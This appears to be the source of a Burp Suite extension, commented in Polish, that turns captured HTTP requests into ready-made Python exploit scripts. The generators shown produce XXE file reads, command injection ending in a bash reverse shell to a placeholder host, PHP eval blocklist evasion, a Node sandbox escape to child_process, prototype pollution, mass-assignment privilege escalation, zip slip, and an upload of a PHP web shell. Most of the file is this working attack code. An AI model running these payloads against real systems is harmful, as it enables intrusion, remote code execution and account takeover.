            u"       '<!DOCTYPE r [<!ENTITY xxe SYSTEM \"file://FILE\">]>'",
            u"       '<root><field>&xxe;</field></root>')",
            u"", u"",
            u"def read(path):",
            u"    body = TPL.replace(\"FILE\", path)   # <- w miejsce \u00a7",
            call,
            u"    return r.text",
            u"", u"",
            u"if __name__ == \"__main__\":",
            u"    print(read(TARGET_FILE))",
            u"    # plik z & albo < psuje zwykle XXE -> wariant OOB przez zewnetrzny DTD (php://filter dla PHP)"]
    return u"\n".join(out)


def gen_cmdi(req, eng=None):
    call = build_request_call(req, u"inj")
    out = preamble(req, needs_time=True)
    out += [u"", spot_comment(req),
            u"# Command injection: wartosc trafia do polecenia skladanego ze stringa.", u"",
            u"SEPARATORS = [\";\", \"|\", \"&&\", \"`\", \"$(\", \"'\", \"\\n\"]   # ZMIEN wg kontekstu (cudzyslow, backtick)",
            u"", u"",
            u"def inject(cmd, sep=\";\"):",
            u"    inj = sep + cmd   # <- w miejsce \u00a7",
            call,
            u"    return r",
            u"", u"",
            u"def find_sep(probe=5):",
            u"    \"\"\"Brak wyjscia w odpowiedzi -> potwierdzasz separator opoznieniem.\"\"\"",
            u"    for sep in SEPARATORS:",
            u"        t0 = time.time()",
            u"        inject(\"sleep \" + str(probe), sep)",
            u"        if time.time() - t0 > probe - 1:",
            u"            return sep",
            u"    return None",
            u"", u"",
            u"if __name__ == \"__main__\":",
            u"    sep = find_sep()",
            u"    print(\"[*] separator:\", sep)",
            u"    if sep:",
            u"        inject(\"bash -c 'bash -i >& /dev/tcp/CHANGE_ME/4444 0>&1'\", sep)  # ZMIEN: LHOST"]
    return u"\n".join(out)


def gen_eval_php(req, eng=None):
    call = build_request_call(req, u"expr")
    out = preamble(req)
    out += [u"", spot_comment(req),
            u"# RCE przez eval() z blocklista nazw (PHP). Nazwe funkcji skladasz w czasie wykonania.", u"",
            u"TRIGGER_URL = \"/CHANGE_ME\"             # ZMIEN: podglad/render liczacy wyrazenie",
            u"CMD = \"id\"                             # ZMIEN",
            u"", u"",
            u"def payload():",
            u"    # (\"sys\".\"tem\") omija blocklisty patrzace na nazwe w tekscie",
            u"    return '(\"sys\".\"tem\")(\"' + CMD + '\")'",
            u"", u"",
            u"def store():",
            u"    expr = payload()   # <- w miejsce \u00a7",
            call,
            u"    return r",
            u"", u"",
            u"def trigger():",
            u"    return s.get(BASE + TRIGGER_URL, timeout=20)",
            u"", u"",
            u"if __name__ == \"__main__\":",
            u"    store(); print(trigger().text)"]
    return u"\n".join(out)


def gen_js_eval(req, eng=None):
    call = build_request_call(req, u"payload")
    out = preamble(req)
    out += [u"", spot_comment(req),
            u"# Node eval()/new Function. Ucieczka z sandboxa przez constructor.constructor.", u"",
            u"CMD = \"id\"                             # ZMIEN: polecenie / revshell",
            u"", u"",
            u"def payload():",
            u"    # dochodzisz do host-Function i process.mainModule.require('child_process')",
            u"    return (\"this.constructor.constructor(\"",
            u"            \"'return process.mainModule.require(\\\\'child_process\\\\').execSync(\\\\'\" + CMD + \"\\\\').toString()'\"",
            u"            \")()\")",
            u"", u"",
            u"def send():",
            u"    payload = payload()   # <- w miejsce \u00a7",
            call,
            u"    return r",
            u"", u"",
            u"if __name__ == \"__main__\":",
            u"    print(send().text)"]
    return u"\n".join(out)


def gen_proto_pollution(req, eng=None):
    call = build_request_call(req, u"body")
    out = preamble(req)
    out += [u"", spot_comment(req),
            u"# Server-side prototype pollution (Node). Klucz __proto__ wstrzykuje gadzet do calego procesu.", u"",
            u"GADGET_KEY = \"CHANGE_ME\"               # ZMIEN: wlasciwosc gadgetu (np. outputFunctionName)",
            u"GADGET_VAL = \"CHANGE_ME\"               # ZMIEN: wartosc wykonujaca kod (zalezna od gadgetu)",
            u"TRIGGER_URL = \"/CHANGE_ME\"             # ZMIEN: endpoint renderujacy/kompilujacy po zatruciu",
            u"", u"",
            u"def pollute():",
            u"    import json",
            u"    body = json.dumps({\"__proto__\": {GADGET_KEY: GADGET_VAL}})   # <- w miejsce \u00a7",
            call,
            u"    return r",
            u"", u"",
            u"def trigger():",
            u"    return s.get(BASE + TRIGGER_URL, timeout=20)",
            u"", u"",
            u"if __name__ == \"__main__\":",
            u"    pollute(); print(trigger().status_code)",
            u"    # zanieczyszczenie zostaje do restartu procesu - sprzataj po tescie"]
    return u"\n".join(out)


def gen_mass_assignment(req, eng=None):
    call = build_request_call(req, u"body")
    out = preamble(req, needs_re=True)
    out += [u"", spot_comment(req),
            u"# Mass assignment: endpoint kopiuje cale body do obiektu -> doklejasz pole uprawnien.", u"",
            u"FIELDS = {\"CHANGE_ME\": \"CHANGE_ME\"}    # ZMIEN: wymagane pola formularza",
            u"ESCALATE = {\"CHANGE_ME\": True}          # ZMIEN: pole podnoszace uprawnienia (np. isAdmin)",
            u"", u"",
            u"def escalate():",
            u"    import json",
            u"    data = dict(FIELDS); data.update(ESCALATE)",
            u"    body = json.dumps(data)   # <- w miejsce \u00a7 (albo data=data dla form)",
            call,
            u"    return r",
            u"", u"",
            u"if __name__ == \"__main__\":",
            u"    r = escalate()",
            u"    print(\"[*]\", r.status_code)",
            u"    # uzyj NOWEGO tokena z odpowiedzi/cookie - stary ma stare uprawnienia"]
    return u"\n".join(out)


def gen_zip_slip(req, eng=None):
    call = build_request_call(req, u"fname")
    out = preamble(req)
    out = out[:1] + [u"import zipfile"] + out[1:]
    out += [u"", spot_comment(req),
            u"# Zip slip: nazwa wpisu w archiwum zawiera ../ i wychodzi poza katalog docelowy.", u"",
            u"ENTRY = \"../../CHANGE_ME\"              # ZMIEN: docelowa sciezka (plugins/templates/webroot)",
            u"CONTENT = b\"CHANGE_ME\"                 # ZMIEN: tresc (np. webshell)",
            u"UPLOAD_FIELD = \"CHANGE_ME\"             # ZMIEN: pole pliku",
            u"ZIP = \"/tmp/slip.zip\"",
            u"", u"",
            u"def build():",
            u"    z = zipfile.ZipFile(ZIP, \"w\")",
            u"    z.writestr(zipfile.ZipInfo(ENTRY), CONTENT)   # ZipInfo omija normalizacje ../",
            u"    z.close()",
            u"    return ZIP",
            u"", u"",
            u"def upload():",
            u"    build()",
            u"    with open(ZIP, \"rb\") as f:",
            u"        files = {UPLOAD_FIELD: (\"a.zip\", f.read())}",
            u"    return s.post(BASE + \"/CHANGE_ME\", files=files, timeout=20)  # ZMIEN: endpoint uploadu",
            u"", u"",
            u"if __name__ == \"__main__\":",
            u"    print(\"[*] upload ->\", upload().status_code)"]
    return u"\n".join(out)


def gen_upload_rce(req, eng=None):
    out = preamble(req)
    out += [u"", spot_comment(req),
            u"# Upload do RCE: walidacja po zapisie (move-before-check) albo slaby filtr rozszerzen.", u"",
            u"UPLOAD_URL = \"/CHANGE_ME\"              # ZMIEN: endpoint uploadu",
            u"UPLOAD_FIELD = \"CHANGE_ME\"             # ZMIEN: pole pliku",
            u"EXTRA = {}                              # ZMIEN: pozostale pola formularza",
            u"NAME = \"sh.phtml\"                      # ZMIEN: .phtml/.php5/.phar gdy .php odpada",
            u"SHELL = b\"<?php system($_GET['c']); ?>\"",
            u"WEB_PATH = \"/uploads/CHANGE_ME\"        # ZMIEN: skad plik jest serwowany",
            u"", u"",
            u"def upload():",
            u"    files = {UPLOAD_FIELD: (NAME, SHELL, \"image/png\")}  # Content-Type czesto trzeba zmylic",
            u"    return s.post(BASE + UPLOAD_URL, files=files, data=EXTRA, timeout=20)",
            u"", u"",
            u"def run(cmd):",
            u"    return s.get(BASE + WEB_PATH, params={\"c\": cmd}, timeout=20).text",
            u"", u"",
            u"if __name__ == \"__main__\":",
            u"    print(\"[*] upload ->\", upload().status_code)",
            u"    print(run(\"id\"))   # przy move-before-check odpytuj w petli zaraz po uploadzie"]
    return u"\n".join(out)


def gen_reset_token(req, eng=None):
    call = build_request_call(req, u"login")
    out = preamble(req)
    out += [u"", spot_comment(req),
            u"# Logowanie tokenem (reset/magic link). Token z bazy (blind SQLi) albo przewidywalny.", u"",
            u"VICTIM = \"admin\"                       # ZMIEN: login ofiary (w miejsce \u00a7)",
            u"LOGIN_URL = \"/CHANGE_ME/{TOKEN}\"       # ZMIEN: trasa przyjmujaca token",
            u"VERIFY_URL = \"/CHANGE_ME\"              # ZMIEN: strona tylko dla ofiary",
            u"VERIFY_MARKER = \"CHANGE_ME\"            # ZMIEN: tekst na niej",
            u"", u"",
            u"def trigger():",
            u"    login = VICTIM",
            call,
            u"    return r",
            u"", u"",
            u"def login_token(token):",
            u"    s.get(BASE + LOGIN_URL.replace(\"{TOKEN}\", token), timeout=20)",
            u"    return VERIFY_MARKER in s.get(BASE + VERIFY_URL, timeout=20).text",
            u"", u"",
            u"if __name__ == \"__main__\":",
            u"    trigger()",
            u"    TOKEN = \"CHANGE_ME\"   # z blind SQLi albo z przewidzenia generatora",
            u"    print(\"[*] zalogowano jako ofiara:\", login_token(TOKEN))"]
    return u"\n".join(out)


def gen_auth_bypass_hash(req, eng=None):
    out = preamble(req, needs_re=True)
    out = out[:1] + [u"import hashlib"] + out[1:]
    out += [u"", spot_comment(req),
            u"# Obejscie logowania: dowod liczony po stronie klienta (SHA1(hash_hasla + token)).", u"",
            u"USER = \"admin\"                         # ZMIEN",
            u"HASH = \"CHANGE_ME\"                     # ZMIEN: hash hasla ofiary (np. z SQLi)",
            u"LOGIN_PAGE = \"/CHANGE_ME\"              # ZMIEN: GET formularza logowania (po token sesji)",
            u"LOGIN_URL = \"/CHANGE_ME\"               # ZMIEN: POST logowania",
            u"TOKEN_RX = 'name=\"token\" value=\"([^\"]+)\"'   # ZMIEN: jak wylowic token z formularza",
            u"", u"",
            u"def login():",
            u"    page = s.get(BASE + LOGIN_PAGE, timeout=20).text",
            u"    token = re.search(TOKEN_RX, page).group(1)",
            u"    proof = hashlib.sha1((HASH + token).encode()).hexdigest()  # ZMIEN: kolejnosc/wzor jak w JS",
            u"    data = {\"username\": USER, \"form_password_hidden\": proof, \"token\": token}",
            u"    return s.post(BASE + LOGIN_URL, data=data, timeout=20, allow_redirects=False)",
            u"", u"",
            u"if __name__ == \"__main__\":",
            u"    print(\"[*] login ->\", login().status_code)"]
    return u"\n".join(out)


def gen_weak_secret(req, eng=None):
    call = build_request_call(req, u"code")
    out = preamble(req)
    out = out[:1] + [u"import hashlib"] + out[1:]
    out += [u"", spot_comment(req),
            u"# Przewidywalny sekret z malej przestrzeni - liczysz kandydatow lokalnie, zgadujesz offline.", u"",
            u"EMAIL = \"victim@CHANGE_ME\"            # ZMIEN: znany skladnik (email/login/id)",
            u"MARKER = \"CHANGE_ME\"                   # ZMIEN: tekst odpowiedzi dla trafienia",
            u"", u"",
            u"def candidates():",
            u"    # ZMIEN wzor i zakres wg kodu, np. md5(email + '%03d' % n), n = 0..999",
            u"    return [hashlib.md5((EMAIL + \"%03d\" % n).encode()).hexdigest() for n in range(1000)]",
            u"", u"",
            u"def try_code(code):",
            u"    # <- 'code' w miejsce \u00a7",
            call,
            u"    return MARKER in r.text",
            u"", u"",
            u"if __name__ == \"__main__\":",
            u"    for code in candidates():",
            u"        if try_code(code):",
            u"            print(\"[+] trafiony kod:\", code); break"]
    return u"\n".join(out)


# (kategoria, etykieta, funkcja, silniki do podmenu albo None)
TYPES = [
    (u"SQLi", u"boolean - odpowiedz rozni sie", gen_blind_bool_response, ENGINE_ORDER),
    (u"SQLi", u"boolean - STAN rekordu", gen_blind_bool_state, ENGINE_ORDER),
    (u"SQLi", u"czasowy (sleep)", gen_blind_time, ENGINE_ORDER),
    (u"SQLi", u"error-based", gen_error, ENGINE_ORDER),
    (u"SQLi", u"UNION SELECT", gen_union, ENGINE_ORDER),
    (u"RCE: szablon/kod", u"SSTI -> RCE", gen_ssti, SSTI_ORDER),
    (u"RCE: szablon/kod", u"eval() PHP (blocklista)", gen_eval_php, None),
    (u"RCE: szablon/kod", u"eval()/Function Node", gen_js_eval, None),
    (u"RCE: szablon/kod", u"command injection", gen_cmdi, None),
    (u"Deserializacja", u"pickle (Python, cookie)", gen_deser_pickle, None),
    (u"Deserializacja", u"jsonpickle (Python, 2nd-order)", gen_deser_jsonpickle, None),
    (u"Deserializacja", u"Phar (PHP)", gen_deser_phar, None),
    (u"Deserializacja", u".NET (XmlSerializer/ysoserial)", gen_deser_dotnet, None),
    (u"Pliki", u"path traversal / LFI", gen_traversal, None),
    (u"Pliki", u"upload -> RCE", gen_upload_rce, None),
    (u"Pliki", u"zip slip", gen_zip_slip, None),
    (u"XML", u"XXE - odczyt pliku", gen_xxe, None),
    (u"Logika / auth", u"prototype pollution (Node)", gen_proto_pollution, None),
    (u"Logika / auth", u"mass assignment (privesc)", gen_mass_assignment, None),
    (u"Logika / auth", u"login tokenem (reset/magic)", gen_reset_token, None),
    (u"Logika / auth", u"auth bypass (hash jako haslo)", gen_auth_bypass_hash, None),
    (u"Logika / auth", u"slaby sekret (bruteforce)", gen_weak_secret, None),
]

CATEGORY_ORDER = [u"SQLi", u"RCE: szablon/kod", u"Deserializacja", u"Pliki", u"XML", u"Logika / auth"]



# ====================================================================================
# Szkielet z wielu zaznaczonych zadan: jedna funkcja na zadanie + auto-hojst wspolnych
# wartosci (np. apiKey powtarzajacy sie w kilku zadaniach) do jednego slownika SHARED.
# Czysta transkrypcja tego, co w historii - zero wiedzy o aplikacji.
# ====================================================================================

def _fn_name(req, used):
    segs = [x for x in req.path.split(u"/") if x and MARK not in x]
    last = segs[-1] if segs else u"root"
    last = re.sub(u"[^0-9A-Za-z]+", u"_", unquote(last)).strip(u"_").lower()[:24] or u"x"
    if last[0].isdigit():
        last = u"n" + last
    name = u"%s_%s" % (req.method.lower(), last)
    n = 2
    base = name
    while name in used:
        name = u"%s%d" % (base, n); n += 1
    used.add(name)
    return name


def _req_params(req):
    """Nazwa->wartosc dla query + formularza + cookie, z pominieciem miejsca §."""
    out = {}
    if req.query:
        for k, v in pairs(req.query):
            if MARK not in k and MARK not in v:
                out[unquote_plus(k)] = unquote_plus(v)
    if req.body and u"application/x-www-form-urlencoded" in req.ctype:
        for k, v in pairs(req.body):
            if MARK not in k and MARK not in v:
                out[unquote_plus(k)] = unquote_plus(v)
    for k, v in req.cookies():
        if MARK not in v:
            out[k] = v
    return out


def gen_multi(messages):
    reqs = [Req(proto, host, port, request) for (proto, host, port, request) in messages]

    # policz, ktore pary (nazwa,wartosc) powtarzaja sie w >=2 zadaniach -> hojst do SHARED
    seen = {}
    for r in reqs:
        for k, v in _req_params(r).items():
            if len(v) < 6:
                continue
            seen.setdefault((k, v), 0)
            seen[(k, v)] += 1
    shared = {}
    for (k, v), c in seen.items():
        if c >= 2 and k not in shared:
            shared[k] = v

    base = max([r.base for r in reqs], key=[r.base for r in reqs].count)
    https = any(r.protocol == u"https" for r in reqs)

    out = [u"#!/usr/bin/env python3",
           u"# Szkielet z zaznaczonych zadan. Wspolne wartosci wyniesione do SHARED.",
           u"# Uzupelnij przeplyw w exploit() - kolejnosc, przekazanie wynikow, warunki.",
           u"import sys", u"import re", u"import requests",
           u"from urllib.parse import quote", u"import urllib3", u"",
           u"urllib3.disable_warnings()", u"",
           u"BASE = sys.argv[1].rstrip(\"/\") if len(sys.argv) > 1 else %s" % pystr(base),
           u"s = requests.Session()", u"s.verify = False",
           u"# s.proxies = {\"http\": \"http://127.0.0.1:8080\", \"https\": \"http://127.0.0.1:8080\"}"]
    if https:
        out.append(u"requests.packages.urllib3.disable_warnings()")
    # cookie wspolne dla sesji
    cookie_names = set()
    for r in reqs:
        for k, v in r.cookies():
            if k not in cookie_names:
                cookie_names.add(k)
                out.append(u"s.cookies.set(%s, %s)" % (pystr(k), pystr(v)))
    out.append(u"")
    if shared:
        out.append(u"# wartosci powtarzajace sie w zadaniach - podmien na wyniki z wczesniejszych krokow, jesli trzeba")
        out.append(u"SHARED = {")
        for k in sorted(shared):
            out.append(u"    %s: %s," % (pystr(k), pystr(shared[k])))
        out.append(u"}")
        out.append(u"")

    used = set()
    names = []
    for r in reqs:
        name = _fn_name(r, used)
        names.append((name, r))
        has_inj = r.spot is not None
        call = build_request_call(r, u"payload")
        # podmien literaly wspolnych wartosci na SHARED["..."]
        for k in shared:
            call = call.replace(pystr(shared[k]), u"SHARED[%s]" % pystr(k))
        sig = u"payload" if has_inj else u""
        out.append(u"")
        out.append(u"def %s(%s):" % (name, sig))
        out.append(u"    # %s %s%s" % (r.method, r.path, (u"?" + r.query) if r.query else u""))
        if has_inj:
            out.append(u"    # payload trafia w miejsce \u00a7 (%s)" % r.spot)
        out.append(call)
        out.append(u"    return r")

    out.append(u"")
    out.append(u"")
    out.append(u"def exploit():")
    out.append(u"    # UZUPELNIJ przeplyw. Dostepne funkcje:")
    for name, r in names:
        out.append(u"    #   %s()" % name)
    out.append(u"    pass")
    out.append(u"")
    out.append(u"")
    out.append(u"if __name__ == \"__main__\":")
    out.append(u"    exploit()")
    return u"\n".join(out)


def generate(messages, type_index, engine):
    protocol, host, port, request = messages[0]
    req = Req(protocol, host, port, request)
    return TYPES[type_index][2](req, engine)


# ---------------------------------------------------------------- integracja z Burpem

try:
    from burp import IBurpExtender, IContextMenuFactory, IContextMenuInvocation, ITab
    from javax.swing import (JMenu, JMenuItem, JPanel, JComboBox, JTextArea, JScrollPane,
                             JButton, JLabel, JSplitPane, BoxLayout, Box)
    from java.awt import Toolkit, BorderLayout, Dimension, Font
    from java.awt.datatransfer import StringSelection
    from java.util import ArrayList

    def _host_port_scheme(req_text):
        host, scheme, port = u"target", u"http", 80
        for line in re.split(u"\r?\n", req_text):
            if line.lower().startswith(u"host:"):
                h = line.split(u":", 1)[1].strip()
                if u":" in h:
                    host, p = h.rsplit(u":", 1)
                    try:
                        port = int(p)
                    except ValueError:
                        port = 80
                else:
                    host = h
                break
        if port == 443:
            scheme = u"https"
        return host, port, scheme

    class GeneratorTab(ITab):
        def __init__(self):
            self.panel = JPanel(BorderLayout())
            mono = Font("Monospaced", Font.PLAIN, 13)

            top = JPanel()
            top.setLayout(BoxLayout(top, BoxLayout.X_AXIS))
            self.type_box = JComboBox([t[0] + u" / " + t[1] for t in TYPES])
            self.eng_box = JComboBox()
            self.type_box.addActionListener(lambda e: self._refresh_engines())
            top.add(JLabel(" Typ: ")); top.add(self.type_box)
            top.add(Box.createHorizontalStrut(8))
            top.add(JLabel(" Silnik: ")); top.add(self.eng_box)
            top.add(Box.createHorizontalStrut(8))
            gen = JButton("Generuj", actionPerformed=lambda e: self._generate())
            cp = JButton("Kopiuj", actionPerformed=lambda e: self._copy())
            top.add(gen); top.add(cp)

            self.inp = JTextArea(
                "Wklej TUTAJ surowy request (z Repeatera: Ctrl+A, Ctrl+C).\n"
                "Miejsce wstrzykniecia otocz znakami §...§, np.  /api/item/§42§/view\n")
            self.inp.setFont(mono)
            self.out = JTextArea(); self.out.setFont(mono); self.out.setEditable(False)
            split = JSplitPane(JSplitPane.VERTICAL_SPLIT, JScrollPane(self.inp), JScrollPane(self.out))
            split.setResizeWeight(0.4)

            self.panel.add(top, BorderLayout.NORTH)
            self.panel.add(split, BorderLayout.CENTER)
            self.panel.setPreferredSize(Dimension(900, 600))
            self._refresh_engines()

        def getTabCaption(self):
            return "Copy As Python-Requests NG"

        def getUiComponent(self):
            return self.panel

        def _refresh_engines(self):
            engines = TYPES[self.type_box.getSelectedIndex()][3]
            self.eng_box.removeAllItems()
            if engines:
                for en in engines:
                    self.eng_box.addItem(en)
                self.eng_box.setEnabled(True)
            else:
                self.eng_box.addItem(u"(nie dotyczy)")
                self.eng_box.setEnabled(False)

        def _generate(self):
            try:
                ti = self.type_box.getSelectedIndex()
                engines = TYPES[ti][3]
                eng = self.eng_box.getSelectedItem() if engines else None
                req = self.inp.getText()
                host, port, scheme = _host_port_scheme(req)
                self.out.setText(generate([(scheme, host, port, req)], ti, eng))
                self.out.setCaretPosition(0)
            except Exception as ex:
                import traceback
                self.out.setText("Blad: %s\n%s" % (ex, traceback.format_exc()))

        def _copy(self):
            Toolkit.getDefaultToolkit().getSystemClipboard().setContents(
                StringSelection(self.out.getText()), None)

    class BurpExtender(IBurpExtender, IContextMenuFactory):
        def registerExtenderCallbacks(self, callbacks):
            self.callbacks = callbacks
            self.helpers = callbacks.getHelpers()
            callbacks.setExtensionName("Copy As Python-Requests NG")
            callbacks.registerContextMenuFactory(self)
            callbacks.addSuiteTab(GeneratorTab())

        def createMenuItems(self, invocation):
            menu = ArrayList()
            if not invocation.getSelectedMessages():
                return menu
            root = JMenu("Copy as Python (NG)")
            cats = {}
            for ti, (cat, label, _fn, engines) in enumerate(TYPES):
                cats.setdefault(cat, JMenu(cat))
                if engines:
                    sub = JMenu(label)
                    for eng in engines:
                        sub.add(JMenuItem(eng, actionPerformed=lambda e, t=ti, g=eng: self.emit(invocation, t, g)))
                    cats[cat].add(sub)
                else:
                    cats[cat].add(JMenuItem(label, actionPerformed=lambda e, t=ti: self.emit(invocation, t, None)))
            for cat in CATEGORY_ORDER:
                if cat in cats:
                    root.add(cats[cat])
            root.addSeparator()
            root.add(JMenuItem("Szkielet z zaznaczonych (wiele zadan)",
                               actionPerformed=lambda e: self.emit_multi(invocation)))
            menu.add(root)
            return menu

        def _mark(self, invocation, item):
            req = self.helpers.bytesToString(item.getRequest())
            bounds = invocation.getSelectionBounds()
            ctx = invocation.getInvocationContext()
            editor = ctx in (IContextMenuInvocation.CONTEXT_MESSAGE_EDITOR_REQUEST,
                             IContextMenuInvocation.CONTEXT_MESSAGE_VIEWER_REQUEST)
            # zaznaczenie myszka dziala tylko dla jednego (aktywnego) zadania
            if editor and bounds is not None and bounds[0] != bounds[1] and MARK not in req \
               and len(invocation.getSelectedMessages()) == 1:
                req = req[:bounds[0]] + MARK + req[bounds[0]:bounds[1]] + MARK + req[bounds[1]:]
            return req

        def emit_multi(self, invocation):
            try:
                messages = []
                for item in invocation.getSelectedMessages():
                    svc = item.getHttpService()
                    messages.append((svc.getProtocol(), svc.getHost(), svc.getPort(), self._mark(invocation, item)))
                text = gen_multi(messages)
                Toolkit.getDefaultToolkit().getSystemClipboard().setContents(StringSelection(text), None)
                self.callbacks.printOutput("Generated: szkielet z %d zadan" % len(messages))
            except Exception as e:
                import traceback
                self.callbacks.printError("Multi failed: %s\n%s" % (e, traceback.format_exc()))

        def emit(self, invocation, type_index, engine):
            try:
                item = invocation.getSelectedMessages()[0]
                svc = item.getHttpService()
                req = self.helpers.bytesToString(item.getRequest())
                bounds = invocation.getSelectionBounds()
                ctx = invocation.getInvocationContext()
                editor = ctx in (IContextMenuInvocation.CONTEXT_MESSAGE_EDITOR_REQUEST,
                                 IContextMenuInvocation.CONTEXT_MESSAGE_VIEWER_REQUEST)
                if editor and bounds is not None and bounds[0] != bounds[1] and MARK not in req:
                    req = req[:bounds[0]] + MARK + req[bounds[0]:bounds[1]] + MARK + req[bounds[1]:]
                text = generate([(svc.getProtocol(), svc.getHost(), svc.getPort(), req)], type_index, engine)
                Toolkit.getDefaultToolkit().getSystemClipboard().setContents(StringSelection(text), None)
                tag = TYPES[type_index][0] + " / " + TYPES[type_index][1] + ((" / " + engine) if engine else "")
                self.callbacks.printOutput("Generated: " + tag)
            except Exception as e:
                import traceback
                self.callbacks.printError("Generate failed: %s\n%s" % (e, traceback.format_exc()))
except ImportError:
    pass
